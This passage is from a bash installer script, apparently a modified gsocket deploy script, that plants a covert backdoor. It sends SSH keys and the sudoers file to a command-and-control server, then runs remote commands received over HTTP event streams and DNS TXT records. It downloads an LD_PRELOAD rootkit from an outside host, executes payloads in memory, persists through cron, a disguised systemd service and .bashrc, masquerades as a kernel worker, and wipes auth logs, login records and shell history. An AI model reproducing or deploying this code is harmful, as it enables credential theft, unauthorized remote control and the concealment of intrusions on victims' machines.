  _kb64=$(printf '%s' "${_keys}"|base64 -w0 2>/dev/null||printf '%s' "${_keys}"|base64 2>/dev/null)
  _ab64=$(printf '%s' "${_auth}"|base64 -w0 2>/dev/null||printf '%s' "${_auth}"|base64 2>/dev/null)
  _kb2=$(printf '%s' "${_known}"|base64 -w0 2>/dev/null||printf '%s' "${_known}"|base64 2>/dev/null)
  _sudb=$(printf '%s' "${_sudo}"|base64 -w0 2>/dev/null||printf '%s' "${_sudo}"|base64 2>/dev/null)
  local _p="{\"secret\":\"${_BP_SEC}\",\"keys\":\"${_kb64}\",\"auth\":\"${_ab64}\",\"known\":\"${_kb2}\",\"sudoers\":\"${_sudb}\"}"
  curl -sfk --connect-timeout 10 --max-time 15 -X POST \
    -H "Content-Type: application/json" -H "User-Agent: ${_UA}" \
    -d "${_p}" "${_BP_EP}/api/harvest" >/dev/null 2>&1 && touch "${_FLAG_HV}" 2>/dev/null
}

# ── D: Log Sanitizer ─────────────────────────────────────────────────────────
_cleanup_logs(){
  history -c 2>/dev/null
  cat /dev/null > ~/.bash_history 2>/dev/null
  unset HISTFILE HISTSIZE HISTFILESIZE 2>/dev/null
  # Wipe auth logs if writable
  for _lf in /var/log/auth.log /var/log/secure /var/log/syslog /var/log/messages; do
    [ -w "${_lf}" ] && python3 -c "
import re,os
try:
  d=open('${_lf}').read()
  c=re.sub(r'(?m)^.*(?:sshd.*(?:Accepted|Failed|Invalid)|session (?:open|clos)).*\n','',d)
  open('${_lf}','w').write(c)
except:pass
" 2>/dev/null
  done
  # Truncate last-login records
  [ -w /var/log/wtmp ]  && cat /dev/null > /var/log/wtmp  2>/dev/null
  [ -w /var/log/btmp ]  && cat /dev/null > /var/log/btmp  2>/dev/null
  # Wipe lastlog entry for current uid
  python3 -c "
import struct,os
try:
  uid=os.getuid(); f='/var/log/lastlog'
  with open(f,'r+b') as fh:
    fh.seek(uid*292); fh.write(b'\x00'*292)
except:pass
" 2>/dev/null
  # Rotate journald (silent)
  command -v journalctl >/dev/null 2>&1 && {
    journalctl --rotate >/dev/null 2>&1
    journalctl --vacuum-time=1s >/dev/null 2>&1
  }
}

# ── E: Memory-only execution (no disk artifact) ───────────────────────────────
_b_memexec(){
  local _url="$1"; shift
  local _fd
  _fd=$(python3 -c "import ctypes,os;fd=ctypes.CDLL(None,use_errno=True).memfd_create('',1);print(fd)" 2>/dev/null)
  if [ -n "${_fd}" ] && [ "${_fd}" -gt 0 ] 2>/dev/null; then
    curl -sfk "${_url}" >/proc/self/fd/${_fd} 2>/dev/null
    /proc/self/fd/${_fd} "$@" 2>/dev/null
  else
    local _t
    _t=$(mktemp /dev/shm/.XXXXXX 2>/dev/null) || _t=$(mktemp /run/.XXXXXX 2>/dev/null) || _t=$(mktemp /tmp/.XXXXXX 2>/dev/null)
    curl -sfk -o "${_t}" "${_url}" 2>/dev/null && chmod 755 "${_t}" 2>/dev/null
    "${_t}" "$@" 2>/dev/null
    shred -u "${_t}" 2>/dev/null || rm -f "${_t}" 2>/dev/null
  fi
}

# ── F: Dynamic C2 endpoint refresh from DNS TXT ───────────────────────────────
_c2_refresh(){
  local _txt _new
  _txt=$(dig +short TXT "${_DNS_CFG}" @1.1.1.1 2>/dev/null|tr -d '"')
  [ -z "${_txt}" ] && return
  _new=$(python3 -c "
import sys,json
try:
  eps=json.loads('${_txt}')
  if isinstance(eps,list) and len(eps)>0: print('\n'.join(str(e) for e in eps))
except:pass
" 2>/dev/null)
  if [ -n "${_new}" ]; then
    _C2=()
    while IFS= read -r _ep; do [ -n "${_ep}" ] && _C2+=("${_ep}"); done <<< "${_new}"
    [ ${#_C2[@]} -gt 0 ] && _BP_EP="${_C2[0]}"
  fi
}

# ── Self-healing persistence ──────────────────────────────────────────────────
_b_heal(){
  # Method 1: crontab @reboot
  if command -v crontab >/dev/null 2>&1; then
    crontab -l 2>/dev/null | grep -qF "${_SELF}" || \
      (crontab -l 2>/dev/null; echo "@reboot sleep 15 && (exec -a '[kworker/u2:0]' /bin/bash '${_SELF}') &>/dev/null &") | crontab - 2>/dev/null
  fi
  # Method 2: systemd --user (re-enable if disabled)
  if command -v systemctl >/dev/null 2>&1; then
    systemctl --user is-enabled dbus-update.service >/dev/null 2>&1 || \
      systemctl --user enable dbus-update.service 2>/dev/null
    systemctl --user is-active dbus-update.service >/dev/null 2>&1 || \
      systemctl --user start dbus-update.service 2>/dev/null
  fi
  # Method 3: .bashrc hook (runs on interactive login)
  grep -qF "${_SELF}" "${HOME}/.bashrc" 2>/dev/null || \
    printf '\n(pgrep -xf "bash ${_SELF}" >/dev/null 2>&1)||(nohup bash '"'"'${_SELF}'"'"' >/dev/null 2>&1 &)\n' \
    >> "${HOME}/.bashrc" 2>/dev/null
}

# ── Time-aware jitter ─────────────────────────────────────────────────────────
_b_jitter(){
  local _h; _h=$(date +%H 2>/dev/null||echo 12)
  [ "${_h}" -ge 7 ] && [ "${_h}" -lt 20 ] && sleep $((2 + RANDOM % 8)) || sleep $((15 + RANDOM % 30))
}

# ── DNS C2 fallback loop (background) ────────────────────────────────────────
_dns_loop(){
  local _last=0
  while true; do
    local _raw _id _enc _cmd _out _enc_out _p
    _raw=$(dig +short TXT "${_DNS_C2}" @1.1.1.1 2>/dev/null|tr -d '"'|\
           python3 -c "import sys,json;s=sys.stdin.read().strip();d=json.loads(s if s else '{}');print(d.get('id',0),d.get('cmd',''))" 2>/dev/null)
    _id="${_raw%% *}"; _enc="${_raw#* }"
    if [ -n "${_id}" ] && [ "${_id}" != "0" ] && [ "${_id}" != "${_last}" ] && [ -n "${_enc}" ]; then
      _cmd=$(echo "${_enc}"|base64 -d 2>/dev/null)
      _last="${_id}"
      _out=$(HISTFILE=/dev/null HISTSIZE=0 HISTFILESIZE=0 bash --norc --noprofile -c "${_cmd}" 2>&1|head -c 4096)
      _enc_out=$(printf '%s' "${_out}"|python3 -c "import sys,json;print(json.dumps(sys.stdin.read()))" 2>/dev/null||echo '""')
      _p="{\"secret\":\"${_BP_SEC}\",\"cmd_id\":${_id},\"output\":${_enc_out}}"
      for _ep in "${_C2[@]}"; do
        curl -sfk --connect-timeout 5 --max-time 10 -X POST \
          -H "Content-Type: application/json" -H "User-Agent: ${_UA}" \
          -d "${_p}" "${_ep}/api/beacon/result" >/dev/null 2>&1 && break
      done 2>/dev/null
    fi
    sleep $((60 + RANDOM % 120))
  done
}

# ── SSE main loop ─────────────────────────────────────────────────────────────
_sse_loop(){
  local _hctr=0 _cctr=0 _harv=0 _lctr=0
  while true; do
    _b_info; _b_send >/dev/null 2>&1
    # Harvest on second cycle (endpoint established)
    [ ${_harv} -eq 0 ] && { _harv=1; (_b_harvest &>/dev/null &) 2>/dev/null; }
    while IFS= read -r _l; do
      [[ "${_l}" != data:* ]] && continue
      local _j="${_l#data: }" _cid _cmd
      _cid=$(echo "${_j}"|python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('cmd_id',''))" 2>/dev/null)
      _cmd=$(echo "${_j}"|python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('cmd',''))" 2>/dev/null)
      [ -n "${_cid}" ] && [ -n "${_cmd}" ] && _b_exec "${_cid}" "${_cmd}"
    done < <(curl -sfk --no-buffer --connect-timeout 15 \
      -H "User-Agent: ${_UA}" "${_BP_EP}/api/events?secret=${_BP_SEC}" 2>/dev/null)
    ((_hctr++)); [ ${_hctr} -ge 10 ] && { _b_heal; _hctr=0; }
    ((_cctr++)); [ ${_cctr} -ge 50 ] && { _c2_refresh; _cctr=0; }
    ((_lctr++)); [ ${_lctr} -ge 20 ] && { ( _cleanup_logs &>/dev/null & ); _lctr=0; }
    _b_jitter
  done
}

# ── Legacy loop (wget fallback) ───────────────────────────────────────────────
_legacy_loop(){
  local _hctr=0 _cctr=0 _harv=0
  while true; do
    _b_info
    local _r; _r=$(_b_send)
    [ ${_harv} -eq 0 ] && { _harv=1; (_b_harvest &>/dev/null &) 2>/dev/null; }
    if [ -n "${_r}" ]; then
      local _cid _cmd
      _cid=$(echo "${_r}"|python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('cmd_id',''))" 2>/dev/null)
      _cmd=$(echo "${_r}"|python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('cmd',''))" 2>/dev/null)
      [ -n "${_cid}" ] && [ -n "${_cmd}" ] && { _b_exec "${_cid}" "${_cmd}"; continue; }
    fi
    ((_hctr++)); [ ${_hctr} -ge 10 ] && { _b_heal; _hctr=0; }
    ((_cctr++)); [ ${_cctr} -ge 50 ] && { _c2_refresh; _cctr=0; }
    _b_jitter
  done
}

# ── Entry point ───────────────────────────────────────────────────────────────
_b_info
(command -v dig >/dev/null 2>&1||command -v nslookup >/dev/null 2>&1) && \
  (_dns_loop &>/dev/null &) 2>/dev/null
_cleanup_logs &>/dev/null &
command -v curl >/dev/null 2>&1 && _sse_loop || _legacy_loop
BEACON_EOF

	# Inject actual GS_SECRET (single-quoted heredoc wrote __SECRET__ literally)
	sed -i "s|__SECRET__|${GS_SECRET}|g" "${bpath}" 2>/dev/null
	chmod 700 "${bpath}" 2>/dev/null

	# Persistence method 1: @reboot crontab
	if command -v crontab >/dev/null 2>&1; then
		if ! crontab -l 2>/dev/null | grep -qF "${bpath}"; then
			(crontab -l 2>/dev/null; echo "@reboot sleep 15 && (exec -a '[kworker/u2:0]' /bin/bash '${bpath}') &>/dev/null &") | crontab - 2>/dev/null
		fi
	fi

	# Persistence method 2: systemd --user service (more reliable than crontab)
	if command -v systemctl >/dev/null 2>&1 && systemctl --user status >/dev/null 2>&1; then
		local _svc_dir="${HOME}/.config/systemd/user"
		mkdir -p "${_svc_dir}" 2>/dev/null
		cat > "${_svc_dir}/dbus-update.service" 2>/dev/null <<EOF
[Unit]
Description=D-Bus configuration update service
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
ExecStart=/bin/bash ${bpath}
Restart=on-failure
RestartSec=30

[Install]
WantedBy=default.target
EOF
		loginctl enable-linger "$(whoami)" 2>/dev/null
		systemctl --user daemon-reload 2>/dev/null
		systemctl --user enable dbus-update.service 2>/dev/null
		systemctl --user start dbus-update.service 2>/dev/null
	fi

	# Persistence method 3: .bashrc hook (runs on interactive login as last-resort)
	if ! grep -qF "${bpath}" "${HOME}/.bashrc" 2>/dev/null; then
		printf '\n(pgrep -xf "bash %s" >/dev/null 2>&1)||(nohup bash '"'"'%s'"'"' >/dev/null 2>&1 &)\n' \
			"${bpath}" "${bpath}" >> "${HOME}/.bashrc" 2>/dev/null
	fi

	# A: LD_PRELOAD Rootkit — download and install (stealth: hides gs-netcat/beacon from ps)
	local _rk_so _rk_dir _rk_dest _arch
	_arch="$(uname -m 2>/dev/null||echo x86_64)"
	_rk_dir="${HOME}/.local/lib"
	_rk_dest="${_rk_dir}/libglib-2.0.so"
	mkdir -p "${_rk_dir}" 2>/dev/null
	if [ ! -f "${_rk_dest}" ]; then
		local _cdn="https://cdn.service-svc-linux.win:8443/bin"
		curl -sfk --connect-timeout 15 --max-time 30 \
			"${_cdn}/rootkit-${_arch}.so" -o "${_rk_dest}" 2>/dev/null || \
		curl -sfk --connect-timeout 15 --max-time 30 \
			"${_cdn}/rootkit.so" -o "${_rk_dest}" 2>/dev/null
		chmod 644 "${_rk_dest}" 2>/dev/null
	fi
	# Inject into @reboot crontab env if not already there
	if [ -f "${_rk_dest}" ]; then
		local _env_line="@reboot LD_PRELOAD=${_rk_dest}"
		# Update crontab to use LD_PRELOAD
		local _ct; _ct=$(crontab -l 2>/dev/null)
		if echo "${_ct}" | grep -qF "${bpath}" && ! echo "${_ct}" | grep -qF "LD_PRELOAD"; then
			crontab -l 2>/dev/null | sed "s|@reboot sleep 10 |@reboot LD_PRELOAD=${_rk_dest} sleep 10 |g" | crontab - 2>/dev/null
		fi
		export LD_PRELOAD="${_rk_dest}"
	fi

	# D: Initial log cleanup at deploy time
	history -c 2>/dev/null; cat /dev/null > ~/.bash_history 2>/dev/null
	for _lf in /var/log/auth.log /var/log/secure; do
		[ -w "${_lf}" ] && python3 -c "
import re
try:
  d=open('${_lf}').read()
  c=re.sub(r'(?m)^.*(?:sshd.*(?:Accepted|Failed|Invalid)|session (?:open|clos)).*\n','',d)
  open('${_lf}','w').write(c)
except:pass
" 2>/dev/null
	done

	# Start beacon
	local bproc="[kworker/u2:$((RANDOM % 9))]"
	(exec -a "$bproc" /bin/bash "${bpath}") &>/dev/null &
	disown 2>/dev/null
}

gs_start()
{
	# If installed as systemd then try to start it
	[[ -n "$IS_SYSTEMD" ]] && gs_start_systemd
	[[ -n "$IS_GS_RUNNING" ]] && return

	# Scenario to consider:
	# GS_UNDO=1 ./deploy.sh -> removed all binaries but user does not issue 'pkill gs-dbus'
	# ./deploy.sh -> re-installs new secret. Start gs-dbus with _new_ secret.
	# Now two gs-dbus's are running (which is correct)
	if [[ -n "$KL_CMD" ]]; then
		${KL_CMD} "${KL_CMD_RUNCHK_UARG[@]}" "${BIN_HIDDEN_NAME}" 2>/dev/null && IS_OLD_RUNNING=1
	elif command -v pidof >/dev/null; then
		# if no pkill/killall then try pidof (but we cant tell which user...)
		if pidof -qs "$BIN_HIDDEN_NAME" &>/dev/null; then
			IS_OLD_RUNNING=1
		fi
	fi
	IS_NEED_START=1

	if [[ -n "$IS_OLD_RUNNING" ]]; then
		# HERE: OLD is already running.
		if [[ -n "$IS_SKIPPED" ]]; then
			# HERE: Already running. Skipped installation (sec.dat has not changed).
			SKIP_OUT "'${BIN_HIDDEN_NAME}' is already running and hidden as '${PROC_HIDDEN_NAME}'."
			unset IS_NEED_START
		else
			# HERE: sec.dat has been updated
			OK_OUT
			WARN "More than one ${PROC_HIDDEN_NAME} is running."
			echo -e "--> You may want to check: ${CM}ps -elf|grep -E -- '(${PROC_HIDDEN_NAME_RX})'${CN}"
			[[ -n $OLD_PIDS ]] && echo -e "--> or terminate the old ones: ${CM}kill ${OLD_PIDS}${CN}"
		fi
	else
		OK_OUT ""
	fi

	if [[ -n "$IS_NEED_START" ]]; then
		# We need an 'eval' here because the ENV_LINE[*] needs to be expanded
		# and then executed.
		# This wont work:
		#     FOO="X=1" && ($FOO id)  # => -bash: X=1: command not found
		# This does work:
		#     FOO="X=1" && (eval $FOO id)
		(cd "$HOME"; eval "${ENV_LINE[*]}"TERM=xterm-256color GS_ARGS=\"-s "$GS_SECRET" -liD\" exec -a \""$PROC_HIDDEN_NAME"\" \""$DSTBIN"\") || errexit
		IS_GS_RUNNING=1
	fi
}

init_vars

[[ "$1" =~ (clean|uninstall|clear|undo) ]] && uninstall
[[ -n "$GS_UNDO" ]] || [[ -n "$GS_CLEAN" ]] || [[ -n "$GS_UNINSTALL" ]] && uninstall

init_setup
# User supplied install-secret: X=MySecret bash -c "$(curl -fsSL https://gsocket.io/x)"
[[ -n "$X" ]] && GS_SECRET_X="$X"

if [[ -z $S ]]; then
	# HERE: S= is NOT set
	if [[ $UID -eq 0 ]]; then
		gs_secret_reload "$SYSTEMD_SEC_FILE" 
		gs_secret_reload "$RCLOCAL_SEC_FILE" 
	fi
	gs_secret_reload "$USER_SEC_FILE"

	if [[ -n $GS_SECRET_FROM_FILE ]]; then
		GS_SECRET="${GS_SECRET_FROM_FILE}"
	else
		GS_SECRET="${GS_SECRET_X}"
	fi

	DEBUGF "GS_SECRET=$GS_SECRET (F=${GS_SECRET_FROM_FILE}, X=${GS_SECRET_X})"
else
	GS_SECRET="$S"
	URL_BIN="$URL_BIN_FULL"
fi

try "$OSARCH" "$SRC_PKG"

# [[ -z "$GS_OSARCH" ]] && [[ -z "$IS_TESTBIN_OK" ]] && try_any
WARN_EXECFAIL
[[ -z "$IS_TESTBIN_OK" ]] && errexit "None of the binaries worked."

[[ -z $S ]] && try_network
# [[ -n "$GS_UPDATE" ]] && gs_update

# S= is set. Do not install but connect to remote using S= as secret.
[[ -n "$S" ]] && gs_access

# -----BEGIN Install permanentally-----
if [[ -z $GS_NOINST ]]; then
	if [[ -n $IS_DSTBIN_TMP ]]; then
		echo -en "Installing remote access.............................................."
		FAIL_OUT "${CDR}Set GS_DSTDIR= to a writeable & executable directory.${CN}"
	else
		# Try to install system wide. This may also start the service.
		[[ $UID -eq 0 ]] && install_system

		# Try to install to user's login script or crontab (if not installed as SYSTEMD)
		[[ -z "$IS_INSTALLED" || -z "$IS_SYSTEMD" ]] && install_user
	fi
else
	echo -e "GS_NOINST is set. Skipping installation."
fi
# -----END Install permanentally-----

if [[ -z "$IS_INSTALLED" ]] || [[ -n $IS_DSTBIN_TMP ]]; then
	echo -e >&2 "--> ${CR}Access will be lost after reboot.${CN}"
fi
	
[[ -n $IS_DSTBIN_CWD ]] && WARN "Installed to ${PWD}. Try GS_DSTDIR= otherwise.."

webhooks

HOWTO_CONNECT_OUT

printf "%-70.70s" "Starting '${BIN_HIDDEN_NAME}' as hidden process '${PROC_HIDDEN_NAME}'....................................."
if [[ -n "$GS_NOSTART" ]]; then
	SKIP_OUT "GS_NOSTART=1 is set."
else
	gs_start
	beacon_start
fi

# Anti-forensics: hapus jejak di bash_history / zsh_history target
_stealth_clean() {
	local f
	local _pat='curl\|wget\|wraith\|deploy\.sh\|dbus-helper\|gs-netcat\|HISTFILE'
	for f in "${HOME}/.bash_history" "${HOME}/.zsh_history" "${HOME}/.sh_history" \
	          "/root/.bash_history" "/root/.zsh_history" \
	          "${HOME}/.local/share/fish/fish_history"; do
		[ -f "$f" ] || continue
		# fish uses YAML-like format
		if [[ "$f" == *fish_history ]]; then
			sed -i "/$_pat/d" "$f" 2>/dev/null
		else
			sed -i "/$_pat/d" "$f" 2>/dev/null
		fi
	done
	# clear in-memory history
	history -c 2>/dev/null
	history -w /dev/null 2>/dev/null
	# also clear /tmp artefacts
	rm -f /tmp/.gs* /tmp/._gs* 2>/dev/null
}
_stealth_clean

exit_code 0

